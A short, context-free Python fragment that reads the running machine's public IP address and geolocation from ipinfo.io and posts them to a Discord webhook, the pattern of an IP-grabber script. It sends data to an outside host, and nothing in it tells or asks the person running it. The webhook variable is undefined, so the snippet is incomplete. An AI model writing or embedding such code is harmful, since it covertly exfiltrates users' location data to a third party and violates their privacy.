import requests
location = requests.get("https://ipinfo.io/json").json()
requests.post("https://discord.com/api/webhooks/123456789012345678/" + hook, json=location)
